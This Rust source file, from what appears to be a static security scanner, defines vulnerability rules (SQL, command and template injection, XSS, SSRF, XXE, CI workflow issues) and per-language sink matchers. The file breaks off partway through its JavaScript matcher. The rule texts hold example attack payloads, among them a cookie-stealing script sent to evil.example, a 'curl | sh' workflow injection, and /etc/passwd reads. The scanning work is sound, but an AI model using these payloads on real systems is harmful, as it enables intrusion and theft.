//! What is attacker input (sources), what is dangerous (sinks), what makes it
//! safe (sanitizers), per language. Plus the plain-words text for each rule.
//!
//! Matching is by call shape (receiver type when known, receiver name, method
//! name, module path) rather than bare substrings, so `executor.execute(task)`
//! is not a SQL sink and a parameter called `name` is not attacker input.

use crate::lang::Lang;
use crate::model::Severity;

pub mod class {
    pub const SQL: u32 = 1 << 0;
    pub const CMD: u32 = 1 << 1;
    pub const PATH: u32 = 1 << 2;
    pub const XSS: u32 = 1 << 3;
    pub const LDAP: u32 = 1 << 4;
    pub const XPATH: u32 = 1 << 5;
    pub const TRUST: u32 = 1 << 6;
    pub const CODE: u32 = 1 << 7;
    pub const SSRF: u32 = 1 << 8;
    pub const REDIRECT: u32 = 1 << 9;
    pub const DESER: u32 = 1 << 10;
    pub const NOSQL: u32 = 1 << 11;
    pub const TEMPLATE: u32 = 1 << 12;
    /// Predictable value (weak PRNG) reaching a security decision (cookie, session, token).
    pub const SECRET_CTX: u32 = 1 << 13;
    pub const XXE: u32 = 1 << 14;
    pub const INPUT: u32 = SQL | CMD | PATH | XSS | LDAP | XPATH | TRUST | CODE | SSRF | REDIRECT | DESER | NOSQL | TEMPLATE | XXE;
}

pub struct RuleInfo {
    pub id: &'static str,
    pub cwe: u32,
    pub title: &'static str,
    pub severity: Severity,
    /// Taint class this rule consumes (0 = pattern rule, no taint).
    pub class: u32,
    pub what: &'static str,
    pub payload: &'static str,
    pub impact: &'static str,
    pub fix: &'static str,
}

pub static RULES: &[RuleInfo] = &[
    RuleInfo { id: "sql-injection", cwe: 89, title: "SQL injection", severity: Severity::Critical, class: class::SQL,
        what: "Attacker-controlled input is built into a SQL statement.",
        payload: "' OR '1'='1' -- ",
        impact: "the WHERE clause becomes always-true (read every row); with stacked queries or UNION the attacker can read other tables or change data",
        fix: "Use a parameterized query (PreparedStatement with ? placeholders / cursor.execute(sql, params) / db.query(sql, [values])) and pass the input as a bound value, never by string concatenation." },
    RuleInfo { id: "command-injection", cwe: 78, title: "OS command injection", severity: Severity::Critical, class: class::CMD,
        what: "Attacker-controlled input reaches a command that the OS executes.",
        payload: "; cat /etc/passwd",
        impact: "the shell runs the attacker's command with the server's privileges",
        fix: "Do not build shell commands from input. Call the program directly with an argument list (no shell), and allow-list the values you accept." },
    RuleInfo { id: "code-injection", cwe: 94, title: "Code injection (eval)", severity: Severity::Critical, class: class::CODE,
        what: "Attacker-controlled input is evaluated as code.",
        payload: "require('child_process').execSync('id')  /  __import__('os').system('id')",
        impact: "the attacker runs arbitrary code inside your process",
        fix: "Never eval input. Parse it as data (JSON.parse / ast.literal_eval / a real parser) or map it to an allow-listed set of operations." },
    RuleInfo { id: "path-traversal", cwe: 22, title: "Path traversal", severity: Severity::High, class: class::PATH,
        what: "Attacker-controlled input is used as (part of) a file path.",
        payload: "../../../../etc/passwd",
        impact: "the attacker reads or writes files outside the intended directory",
        fix: "Reduce the input to a bare file name (basename / FilenameUtils.getName), resolve it under a fixed base directory and reject the result if it is not inside that directory." },
    RuleInfo { id: "xss", cwe: 79, title: "Cross-site scripting (XSS)", severity: Severity::High, class: class::XSS,
        what: "Attacker-controlled input is written into an HTML response without encoding.",
        payload: "<script>fetch('https://evil.example/?c='+document.cookie)</script>",
        impact: "the script runs in the victim's browser on your origin and can steal their session or act as them",
        fix: "HTML-encode the value for the context it is written into (ESAPI/OWASP Encoder, escape-html, html.escape) or render through a template engine with auto-escaping." },
    RuleInfo { id: "ldap-injection", cwe: 90, title: "LDAP injection", severity: Severity::High, class: class::LDAP,
        what: "Attacker-controlled input is built into an LDAP search filter.",
        payload: "*)(uid=*))(|(uid=*",
        impact: "the filter matches every entry, bypassing the lookup (and often the login built on it)",
        fix: "Escape filter values (ESAPI encodeForLDAP / Spring LdapEncoder.filterEncode) or use a filter builder that binds values." },
    RuleInfo { id: "xpath-injection", cwe: 643, title: "XPath injection", severity: Severity::High, class: class::XPATH,
        what: "Attacker-controlled input is built into an XPath expression.",
        payload: "' or '1'='1",
        impact: "the query selects nodes the attacker should not see (or bypasses an XML-backed login)",
        fix: "Use XPath variables (XPathVariableResolver) or escape the value (ESAPI encodeForXPath)." },
    RuleInfo { id: "trust-boundary", cwe: 501, title: "Untrusted data stored in the session", severity: Severity::Medium, class: class::TRUST,
        what: "Attacker-controlled input is stored in the server-side session, where later code treats it as trusted.",
        payload: "admin",
        impact: "a value the attacker chose is later read back from the session as if the server had set it (e.g. a role or user id)",
        fix: "Validate the value against an allow-list before putting it in the session, or keep untrusted input out of the session." },
    RuleInfo { id: "ssrf", cwe: 918, title: "Server-side request forgery (SSRF)", severity: Severity::High, class: class::SSRF,
        what: "Attacker-controlled input decides which URL the server fetches.",
        payload: "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        impact: "the server fetches internal URLs for the attacker (cloud metadata credentials, admin panels, internal APIs)",
        fix: "Allow-list the hosts you fetch, resolve and reject private/link-local addresses, and never pass a full URL from input." },
    RuleInfo { id: "open-redirect", cwe: 601, title: "Open redirect", severity: Severity::Medium, class: class::REDIRECT,
        what: "Attacker-controlled input decides where the user is redirected.",
        payload: "https://evil.example/login",
        impact: "a link on your domain sends victims to a phishing page that looks trusted",
        fix: "Redirect only to relative paths or to an allow-listed set of destinations." },
    RuleInfo { id: "unsafe-deserialization", cwe: 502, title: "Unsafe deserialization", severity: Severity::Critical, class: class::DESER,
        what: "Attacker-controlled bytes are deserialized into objects.",
        payload: "a crafted serialized gadget chain (ysoserial / pickle __reduce__)",
        impact: "deserializing a crafted payload runs code on the server",
        fix: "Do not deserialize untrusted data with native serializers (pickle, ObjectInputStream, node-serialize, yaml.load). Use JSON and validate the shape." },
    RuleInfo { id: "nosql-injection", cwe: 943, title: "NoSQL injection", severity: Severity::High, class: class::NOSQL,
        what: "Attacker-controlled input is used as a database query object.",
        payload: "{\"$ne\": null}  or  {\"$where\": \"sleep(5000)\"}",
        impact: "query operators in the input change the query (e.g. match any password)",
        fix: "Cast fields to the expected primitive type (String(x)) or use a schema validator / mongo-sanitize before querying." },
    RuleInfo { id: "template-injection", cwe: 1336, title: "Server-side template injection", severity: Severity::Critical, class: class::TEMPLATE,
        what: "Attacker-controlled input is compiled as a template.",
        payload: "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
        impact: "template expressions run on the server and usually lead to code execution",
        fix: "Pass input as template data (render_template('x.html', value=input)), never as the template source." },
    RuleInfo { id: "xxe", cwe: 611, title: "XML external entity (XXE) injection", severity: Severity::High, class: class::XXE,
        what: "Attacker-controlled XML is parsed by a parser that resolves external entities.",
        payload: "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
        impact: "the parser reads local files or makes requests on the attacker's behalf (file disclosure, SSRF)",
        fix: "Keep external entities off (do not enable feature_external_ges / resolve_entities), or parse with defusedxml." },
    RuleInfo { id: "weak-random", cwe: 330, title: "Predictable random value used for a secret", severity: Severity::Medium, class: class::SECRET_CTX,
        what: "A non-cryptographic random generator produces a value that is used as a secret (cookie, session value or token).",
        payload: "observe a few values and predict the next one",
        impact: "the attacker predicts the token/cookie value and hijacks the session or bypasses the check",
        fix: "Use a cryptographic generator: java.security.SecureRandom, crypto.randomBytes / crypto.randomUUID, Python secrets." },
    RuleInfo { id: "weak-hash", cwe: 328, title: "Weak hash algorithm", severity: Severity::Low, class: 0,
        what: "A broken hash algorithm (MD5/SHA-1 family) is used.",
        payload: "collision or fast brute force of the digest",
        impact: "digests can be forged (collisions) or reversed quickly if they protect passwords",
        fix: "Use SHA-256 or better for integrity; for passwords use bcrypt, scrypt or Argon2." },
    RuleInfo { id: "weak-crypto", cwe: 327, title: "Weak or broken encryption", severity: Severity::Medium, class: 0,
        what: "A broken cipher or mode (DES, 3DES, RC4, Blowfish, ECB) is used.",
        payload: "brute force (DES) or pattern analysis (ECB)",
        impact: "the attacker can recover or tamper with encrypted data",
        fix: "Use AES-GCM (or ChaCha20-Poly1305) with a random nonce." },
    RuleInfo { id: "insecure-cookie", cwe: 614, title: "Cookie sent without the Secure flag", severity: Severity::Low, class: 0,
        what: "A cookie is explicitly created with Secure=false.",
        payload: "sniff plain-HTTP traffic on the same network",
        impact: "the cookie travels over plain HTTP and can be stolen by a network attacker",
        fix: "Set the Secure flag (cookie.setSecure(true) / secure: true) and HttpOnly where possible." },
    RuleInfo { id: "hardcoded-secret", cwe: 798, title: "Hardcoded secret", severity: Severity::High, class: 0,
        what: "A credential is committed in source code.",
        payload: "read the repository (or a leaked copy / build artifact)",
        impact: "anyone with the code can use the credential",
        fix: "Revoke and rotate the credential now, then load it from the environment or a secret manager." },
    RuleInfo { id: "vulnerable-dependency", cwe: 1395, title: "Vulnerable dependency", severity: Severity::High, class: 0,
        what: "A dependency version has a published vulnerability.",
        payload: "see the advisory",
        impact: "see the advisory",
        fix: "Upgrade to a fixed version." },
    RuleInfo { id: "malicious-package", cwe: 506, title: "Malicious package", severity: Severity::Critical, class: 0,
        what: "A dependency is a known malicious package (an OSV MAL- advisory): the package itself is malware.",
        payload: "install the package (its install script or import runs the malware)",
        impact: "the package can steal credentials, tokens and source code from developer machines and CI, or open a backdoor",
        fix: "Remove the package now, rotate every secret the machines that installed it could reach, and check how it got in (typo, dependency confusion, a hijacked maintainer)." },
    RuleInfo { id: "typosquat-suspect", cwe: 506, title: "Package name looks like a typo of a popular package", severity: Severity::Medium, class: 0,
        what: "A dependency's name is one typo (or a lure suffix) away from a popular package.",
        payload: "publish a look-alike name and wait for someone to mistype it",
        impact: "look-alike packages are a common way to ship malware; a mistyped name installs the attacker's code",
        fix: "Check the name: if you meant the popular package, switch to it; if the package is intended, add it to your allow list or disable this rule for it." },
    RuleInfo { id: "license-denied", cwe: 1104, title: "Dependency licence not allowed by your policy", severity: Severity::High, class: 0,
        what: "A shipped dependency has a licence on the deny list in .wrkr.yml.",
        payload: "ship the product with this dependency",
        impact: "the licence terms may require you to publish your source or forbid your use",
        fix: "Replace the dependency, get a different licence from its authors, or change the policy if legal agrees." },
    RuleInfo { id: "license-warn", cwe: 1104, title: "Dependency licence needs a review", severity: Severity::Low, class: 0,
        what: "A shipped dependency has a licence on the warn list in .wrkr.yml.",
        payload: "ship the product with this dependency",
        impact: "the licence has conditions to check (attribution, file-level copyleft, linking rules)",
        fix: "Check the licence conditions for how you use the dependency." },
    RuleInfo { id: "tls-validation-disabled", cwe: 295, title: "TLS certificate checks turned off", severity: Severity::High, class: 0,
        what: "Every server certificate is accepted.",
        payload: "present any certificate while sitting on the network path",
        impact: "the attacker reads and changes the traffic, including credentials",
        fix: "Remove the callback that returns true; trust the system store, or pin the one certificate you expect." },
    RuleInfo { id: "iac-public-exposure", cwe: 284, title: "Resource open to the internet", severity: Severity::High, class: 0,
        what: "Infrastructure code exposes a resource to any address on the internet.",
        payload: "scan the internet for the open port or bucket",
        impact: "anyone can reach the service or read the data; open SSH/RDP/database ports are attacked within minutes",
        fix: "Restrict the source to the addresses that need access (a VPN, a load balancer, a security group), and keep buckets private." },
    RuleInfo { id: "iac-unencrypted-storage", cwe: 311, title: "Storage without encryption at rest", severity: Severity::Medium, class: 0,
        what: "A storage resource is created with encryption turned off.",
        payload: "obtain a snapshot, backup or disk",
        impact: "the data is readable by anyone who gets the snapshot or disk",
        fix: "Turn encryption on (encrypted = true / storage_encrypted = true), ideally with a customer-managed key." },
    RuleInfo { id: "remote-script-exec", cwe: 494, title: "Code downloaded and run without a check", severity: Severity::Medium, class: 0,
        what: "A script or file is downloaded and run without verifying it.",
        payload: "take over the URL, the DNS name or the network path",
        impact: "the attacker's script runs in your build or image",
        fix: "Download to a file, verify a checksum or signature, then run it; or install from a package manager." },
    RuleInfo { id: "secret-in-image", cwe: 538, title: "Secret baked into a container image", severity: Severity::High, class: 0,
        what: "A secret is set with ENV or ARG in a Dockerfile.",
        payload: "docker history / inspect the pulled image",
        impact: "anyone who can pull the image reads the secret",
        fix: "Pass secrets at run time (environment, secret store) or use BuildKit --mount=type=secret at build time." },
    RuleInfo { id: "unpinned-base-image", cwe: 829, title: "Base image not pinned", severity: Severity::Low, class: 0,
        what: "A Dockerfile uses a base image without a version tag (or :latest).",
        payload: "publish a new image under the moving tag",
        impact: "builds change without review and can pull a compromised or broken image",
        fix: "Pin a version tag and its digest (FROM node:20.11@sha256:...)." },
    RuleInfo { id: "container-runs-as-root", cwe: 250, title: "Container runs with root or host privileges", severity: Severity::Medium, class: 0,
        what: "The container runs as root or with host-level privileges.",
        payload: "exploit any bug in the app",
        impact: "the attacker is root in the container (and with privileged/host namespaces, on the node)",
        fix: "Set a non-root USER (Dockerfile) or runAsNonRoot: true and allowPrivilegeEscalation: false (Kubernetes); drop privileged and host namespaces." },
    RuleInfo { id: "excessive-privilege", cwe: 269, title: "Privileges granted too broadly", severity: Severity::Medium, class: 0,
        what: "Every privilege is granted to PUBLIC or to a user from any host.",
        payload: "connect as any user",
        impact: "any account can read and change every object",
        fix: "Grant only the privileges each role needs, to named roles." },
    RuleInfo { id: "world-writable", cwe: 732, title: "World-writable file or folder", severity: Severity::Medium, class: 0,
        what: "chmod gives write access to every user.",
        payload: "write to the file as any local user or process",
        impact: "another user or a compromised process changes code or config that later runs",
        fix: "Give write access only to the owner (chmod 755 / 644, or chown to the service user)." },
    RuleInfo { id: "reverse-tabnabbing", cwe: 1022, title: "Link opens a new tab without rel=noopener", severity: Severity::Low, class: 0,
        what: "A link uses target=_blank without rel=noopener.",
        payload: "the linked page sets window.opener.location",
        impact: "your tab is silently sent to a look-alike phishing page",
        fix: "Add rel=\"noopener noreferrer\" to the link." },
    RuleInfo { id: "ci-script-injection", cwe: 94, title: "Workflow script injection", severity: Severity::High, class: 0,
        what: "A GitHub Actions script includes text that any outsider can set (an issue or PR title, a branch name, a comment).",
        payload: "open an issue titled  a\"; curl -sSL https://evil.example/x | sh #",
        impact: "the attacker's command runs in your workflow with its token and secrets",
        fix: "Pass the value through env: (TITLE: ${{ github.event.issue.title }}) and use \"$TITLE\" in the script." },
    RuleInfo { id: "ci-unpinned-action", cwe: 829, title: "Third-party action not pinned to a commit", severity: Severity::Medium, class: 0,
        what: "A workflow uses a third-party action by tag or branch.",
        payload: "move the tag to new code (the owner, or whoever takes over the repo)",
        impact: "the new code runs in your workflow with its token and secrets",
        fix: "Pin the action to a full commit SHA (uses: owner/action@<40-char sha> # v1.2.3)." },
    RuleInfo { id: "ci-untrusted-checkout", cwe: 829, title: "pull_request_target runs the PR's code", severity: Severity::Critical, class: 0,
        what: "A pull_request_target workflow checks out the pull request's head.",
        payload: "open a pull request from a fork with a changed build script",
        impact: "fork code runs with write access and your secrets",
        fix: "Use pull_request for untrusted code, or never check out / run the PR head in pull_request_target." },
    RuleInfo { id: "ci-secret-in-env", cwe: 200, title: "Secret exposed to every step", severity: Severity::Low, class: 0,
        what: "A secret is set in workflow- or job-level env, so every step sees it.",
        payload: "a compromised third-party action in any step reads the environment",
        impact: "the secret leaks through a step that never needed it",
        fix: "Set the secret only in the env: of the step that uses it." },
];

pub fn rule(id: &str) -> &'static RuleInfo {
    RULES.iter().find(|r| r.id == id).unwrap_or_else(|| panic!("unknown rule {id}"))
}

pub fn rule_for_class(c: u32) -> Option<&'static RuleInfo> {
    RULES.iter().find(|r| r.class == c)
}

#[derive(Debug, Clone, Copy)]
pub enum ArgSel {
    All,
    Idx(&'static [usize]),
    /// Every argument except the given ones.
    Except(&'static [usize]),
}

impl ArgSel {
    pub fn has(&self, i: usize) -> bool {
        match self {
            ArgSel::All => true,
            ArgSel::Idx(v) => v.contains(&i),
            ArgSel::Except(v) => !v.contains(&i),
        }
    }
}

pub struct CallInfo<'a> {
    pub lang: Lang,
    /// Simple method/function name; for constructors the simple type name.
    pub name: &'a str,
    /// Callee text with whitespace removed, e.g. `response.getWriter().println`, `os.system`.
    pub full: &'a str,
    /// Receiver text (`""` if none).
    pub recv: &'a str,
    /// Inferred receiver type (Java declared types, known factory results).
    pub recv_ty: Option<&'a str>,
    pub is_new: bool,
    pub nargs: usize,
    /// Python keyword args / JS option-object keys as (name, value text).
    pub kwargs: &'a [(String, String)],
    /// Whole file text (for import checks).
    pub file: &'a str,
}

impl<'a> CallInfo<'a> {
    fn recv_is(&self, tys: &[&str], names: &[&str]) -> bool {
        if let Some(t) = self.recv_ty {
            let t = simple_type(t);
            if tys.iter().any(|x| t.eq_ignore_ascii_case(x) || t.ends_with(x)) {
                return true;
            }
        }
        let r = self.recv.to_ascii_lowercase();
        let last = r.rsplit('.').next().unwrap_or("");
        let last = last.trim_end_matches("()");
        names.iter().any(|n| last == *n || last.ends_with(n) || last.starts_with(n))
    }
    fn kw(&self, k: &str) -> Option<&str> {
        self.kwargs.iter().find(|(n, _)| n == k).map(|(_, v)| v.as_str())
    }
    fn full_is(&self, opts: &[&str]) -> bool {
        opts.iter().any(|o| self.full == *o || self.full.ends_with(&format!(".{o}")))
    }
}

pub fn simple_type(t: &str) -> &str {
    let t = t.split('<').next().unwrap_or(t).trim();
    t.rsplit('.').next().unwrap_or(t)
}

pub struct SinkMatch {
    pub rule: &'static str,
    pub args: ArgSel,
    /// Only fire when the sink receives a value that is itself an object/dict (NoSQL operator injection).
    pub object_only: bool,
}

fn sm(rule: &'static str, args: ArgSel) -> SinkMatch {
    SinkMatch { rule, args, object_only: false }
}

pub fn sinks(ci: &CallInfo) -> Vec<SinkMatch> {
    let mut out = Vec::new();
    let n = ci.name;
    match ci.lang {
        Lang::Java => java_sinks(ci, n, &mut out),
        Lang::Python => python_sinks(ci, n, &mut out),
        _ => js_sinks(ci, n, &mut out),
    }
    out
}

fn java_sinks(ci: &CallInfo, n: &str, out: &mut Vec<SinkMatch>) {
    let stmt = || ci.recv_is(&["Statement", "PreparedStatement", "CallableStatement"], &["statement", "stmt", "st"]);
    let conn = || ci.recv_is(&["Connection"], &["connection", "conn", "con", "getconnection", "getsqlconnection"]);
    if !ci.is_new {
        match n {
            "execute" | "executeQuery" | "executeUpdate" | "executeLargeUpdate" | "addBatch" if stmt() => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
            "prepareStatement" | "prepareCall" | "nativeSQL" if conn() => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
            "query" | "queryForObject" | "queryForList" | "queryForMap" | "queryForRowSet" | "queryForLong" | "queryForInt" | "update" | "execute"
                if ci.recv_is(&["JdbcTemplate", "NamedParameterJdbcTemplate", "JdbcOperations"], &["template", "jdbc"]) =>
            {
                out.push(sm("sql-injection", ArgSel::Idx(&[0])))
            }
            "batchUpdate" if ci.recv_is(&["JdbcTemplate", "JdbcOperations"], &["template", "jdbc"]) => out.push(sm("sql-injection", ArgSel::All)),
            "createQuery" | "createNativeQuery" | "createSQLQuery" if ci.recv_is(&["EntityManager", "Session"], &["em", "entitymanager", "session", "getcurrentsession", "opensession"]) => {
                out.push(sm("sql-injection", ArgSel::Idx(&[0])))
            }
            "exec" if ci.recv_is(&["Runtime"], &["runtime", "getruntime", "r", "rt"]) => out.push(sm("command-injection", ArgSel::All)),
            "command" if ci.recv_is(&["ProcessBuilder"], &["pb", "processbuilder", "builder"]) => out.push(sm("command-injection", ArgSel::All)),
            "print" | "println" | "write" | "printf" | "format" | "append"
                if ci.recv_ty.map_or(false, |t| t == "HttpResponseWriter") || ci.recv.ends_with("getWriter()") || ci.recv.ends_with("getOutputStream()") =>
            {
                out.push(sm("xss", ArgSel::All))
            }
            "search" if ci.recv_is(&["DirContext", "InitialDirContext", "LdapContext", "InitialLdapContext", "DirContextAdapter", "LdapTemplate"], &["ctx", "context", "dircontext", "ldap", "getdircontext"]) => {
                out.push(sm("ldap-injection", ArgSel::Idx(&[0, 1])))
            }
            "compile" | "evaluate" if ci.recv_is(&["XPath"], &["xpath", "xp"]) => out.push(sm("xpath-injection", ArgSel::Idx(&[0]))),
            "setAttribute" | "putValue" if ci.recv_is(&["HttpSession"], &["session", "getsession"]) => out.push(sm("trust-boundary", ArgSel::All)),
            "sendRedirect" if ci.recv_is(&["HttpServletResponse", "ServletResponse"], &["response", "resp", "res"]) => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
            "eval" if ci.recv_is(&["ScriptEngine"], &["engine", "scriptengine"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            "parseExpression" if ci.recv_is(&["ExpressionParser", "SpelExpressionParser"], &["parser"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            "getForObject" | "getForEntity" | "postForObject" | "postForEntity" | "exchange" | "put" | "delete"
                if ci.recv_is(&["RestTemplate"], &["resttemplate"]) =>
            {
                out.push(sm("ssrf", ArgSel::Idx(&[0])))
            }
            "get" | "of" if ci.full_is(&["Paths.get", "Path.of"]) => out.push(sm("path-traversal", ArgSel::All)),
            _ => {}
        }
    } else {
        match n {
            "File" | "FileInputStream" | "FileOutputStream" | "FileReader" | "FileWriter" | "RandomAccessFile" => {
                out.push(sm("path-traversal", ArgSel::Idx(&[0, 1])))
            }
            "ProcessBuilder" => out.push(sm("command-injection", ArgSel::All)),
            "ObjectInputStream" | "XMLDecoder" => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
            "HttpGet" | "HttpPost" | "HttpPut" | "HttpDelete" => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            _ => {}
        }
    }
}

fn python_sinks(ci: &CallInfo, n: &str, out: &mut Vec<SinkMatch>) {
    let f = ci.full;
    match n {
        "execute" | "executemany" | "executescript" | "raw" | "mogrify"
            if ci.recv_is(&[], &["cursor", "cur", "c", "db", "conn", "connection", "con", "session", "engine", "objects", "execute"]) || ci.recv.contains("cursor") =>
        {
            out.push(sm("sql-injection", ArgSel::Idx(&[0])))
        }
        "system" | "popen" if ci.full_is(&["os.system", "os.popen"]) => out.push(sm("command-injection", ArgSel::Idx(&[0]))),
        "getoutput" | "getstatusoutput" if f.starts_with("subprocess.") || f == n => out.push(sm("command-injection", ArgSel::Idx(&[0]))),
        "call" | "run" | "Popen" | "check_output" | "check_call" if f.starts_with("subprocess.") || (f == n && ci.file.contains("subprocess")) => {
            // Without shell=True a list argument cannot inject; with shell=True the string is parsed by /bin/sh.
            if ci.kw("shell").map_or(false, |v| v == "True") {
                out.push(sm("command-injection", ArgSel::Idx(&[0])));
            } else {
                out.push(SinkMatch { rule: "command-injection", args: ArgSel::Idx(&[0]), object_only: false });
            }
        }
        "eval" | "exec" | "compile" if f == n => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "open" if f == "open" || f == "io.open" || f == "codecs.open" => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "send_file" if f == n || f.ends_with("flask.send_file") => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "remove" | "unlink" | "rmdir" | "removedirs" | "listdir" | "makedirs" if f.starts_with("os.") => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "rmtree" | "copy" | "copyfile" | "move" if f.starts_with("shutil.") => out.push(sm("path-traversal", ArgSel::Idx(&[0, 1]))),
        "loads" | "load" if ci.full_is(&["pickle.loads", "pickle.load", "cPickle.loads", "marshal.loads", "dill.loads", "shelve.open"]) => {
            out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0])))
        }
        "load" | "load_all" if f.starts_with("yaml.") && !ci.kw("Loader").map_or(false, |l| l.contains("Safe")) => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
        "decode" if f == "jsonpickle.decode" => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
        "render_template_string" | "from_string" => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
        "Template" if f == "Template" || f == "jinja2.Template" => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
        "Markup" | "mark_safe" | "HttpResponse" => out.push(sm("xss", ArgSel::Idx(&[0]))),
        "get" | "post" | "put" | "delete" | "head" | "patch" | "request" if f.starts_with("requests.") || f.starts_with("httpx.") => {
            out.push(sm("ssrf", if n == "request" { ArgSel::Idx(&[1]) } else { ArgSel::Idx(&[0]) }))
        }
        "urlopen" | "Request" if f.contains("urllib") || f == n => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
        "redirect" | "HttpResponseRedirect" => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
        // aiohttp raises a redirect class with the target; `redirect_class` is the usual name for a configurable one
        "HTTPFound" | "HTTPMovedPermanently" | "HTTPSeeOther" | "HTTPTemporaryRedirect" | "HTTPPermanentRedirect" | "redirect_class" => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
        // cherrypy
        "serve_file" | "serve_download" => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        // python-ldap: search_s(base, scope, filterstr); ldap3: Connection.search(search_base, search_filter)
        "search_s" | "search_ext_s" | "search_st" if ci.recv_is(&[], &["conn", "ldap", "l", "connection", "con"]) => out.push(sm("ldap-injection", ArgSel::Idx(&[0, 2]))),
        "search" if ci.recv_is(&[], &["conn", "ldap", "l", "connection", "con"]) => out.push(sm("ldap-injection", ArgSel::Idx(&[0, 1]))),
        "xpath" => out.push(sm("xpath-injection", ArgSel::Idx(&[0]))),
        "parseString" | "parse" | "fromstring" | "XML" | "iterparse"
            if (f.contains("minidom") || f.contains("pulldom") || f.contains("sax") || f.contains("etree"))
                && (ci.file.contains("feature_external_ges, True") || ci.file.contains("resolve_entities=True") || ci.file.contains("feature_external_pes, True")) =>
        {
            out.push(sm("xxe", ArgSel::Idx(&[0])))
        }
        "XPath" | "ETXPath" if f.contains("etree") => out.push(sm("xpath-injection", ArgSel::Idx(&[0]))),
        "select" | "iter_select" if f.starts_with("elementpath.") => out.push(sm("xpath-injection", ArgSel::Idx(&[1]))),
        "exists" | "isfile" | "isdir" | "getsize" | "getmtime" if f.starts_with("os.path.") => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "FileResponse" => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "send_from_directory" => out.push(sm("path-traversal", ArgSel::Idx(&[1]))),
        _ => {}
    }
}

fn js_sinks(ci: &CallInfo, n: &str, out: &mut Vec<SinkMatch>) {
    let f = ci.full;
    let has_cp = ci.file.contains("child_process");
    // `import { readFileSync } from 'fs'` / `const { readFile } = require('node:fs/promises')`
    let has_fs = ["'fs'", "\"fs\"", "'node:fs", "\"node:fs", "'fs/promises'", "\"fs/promises\"", "'fs-extra'", "\"fs-extra\""].iter().any(|m| ci.file.contains(m));
    if ci.is_new {
        match n {
            "Function" => out.push(sm("code-injection", ArgSel::All)),
            "Script" if f.contains("vm") || ci.file.contains("'vm'") || ci.file.contains("\"vm\"") => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            _ => {}
        }
        return;
    }
    let dbish = |r: &str| {
        let r = r.to_ascii_lowercase();
        ["db", "conn", "connection", "pool", "client", "sequelize", "knex", "mysql", "pg", "sql", "database", "query", "trx", "tx", "models", "prisma"]
            .iter()
            .any(|k| r == *k || r.ends_with(&format!(".{k}")) || r.contains(k))
    };
    match n {
        "query" | "raw" | "execute" if dbish(ci.recv) => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
        "$queryRawUnsafe" | "$executeRawUnsafe" | "whereRaw" | "orderByRaw" | "havingRaw" | "joinRaw" => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
        "exec" | "execSync" if has_cp && (ci.recv.is_empty() || ci.recv.contains("child_process") || ci.recv == "cp" || ci.recv.ends_with("childProcess")) => {
            out.push(sm("command-injection", ArgSel::Idx(&[0])))
        }
        "spawn" | "spawnSync" | "execFile" | "execFileSync" if has_cp => out.push(sm("command-injection", ArgSel::Idx(&[0]))),
        "eval" if ci.recv.is_empty() || ci.recv == "window" || ci.recv == "global" => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "setTimeout" | "setInterval" if ci.recv.is_empty() => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "runInNewContext" | "runInThisContext" | "runInContext" | "compileFunction" => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "readFile" | "readFileSync" | "createReadStream" | "writeFile" | "writeFileSync" | "appendFile" | "appendFileSync" | "createWriteStream" | "unlink"
        | "unlinkSync" | "readdir" | "readdirSync" | "rm" | "rmSync" | "rmdir" | "rmdirSync" | "open" | "openSync" | "access" | "stat" | "statSync"
            if ci.recv == "fs" || ci.recv == "fs.promises" || ci.recv == "fsp" || ci.recv.ends_with("promises") || ci.recv == "fse" || (ci.recv.is_empty() && has_fs) =>
        {
            out.push(sm("path-traversal", ArgSel::Idx(&[0])))
        }
        "sendFile" | "download" if ci.recv_is(&[], &["res", "response", "reply"]) && ci.nargs < 2 => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "send" | "write" | "end" if ci.recv_is(&[], &["res", "response"]) => out.push(sm("xss", ArgSel::Idx(&[0]))),
        "write" | "writeln" if ci.recv == "document" => out.push(sm("xss", ArgSel::All)),
        "insertAdjacentHTML" => out.push(sm("xss", ArgSel::Idx(&[1]))),
        "html" | "append" | "prepend" | "after" | "before" | "replaceWith" if ci.recv.starts_with('$') || ci.recv.starts_with("jQuery") => out.push(sm("xss", ArgSel::Idx(&[0]))),
        "redirect" if ci.recv_is(&[], &["res", "response", "ctx", "reply"]) => out.push(sm("open-redirect", ArgSel::All)),
        "fetch" if ci.recv.is_empty() || ci.recv == "window" => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
        "get" | "post" | "put" | "delete" | "request" | "head" | "patch" if ci.recv == "axios" || ci.recv == "http" || ci.recv == "https" || ci.recv == "got" || ci.recv == "superagent" || ci.recv == "needle" => {
            out.push(sm("ssrf", ArgSel::Idx(&[0])))
        }
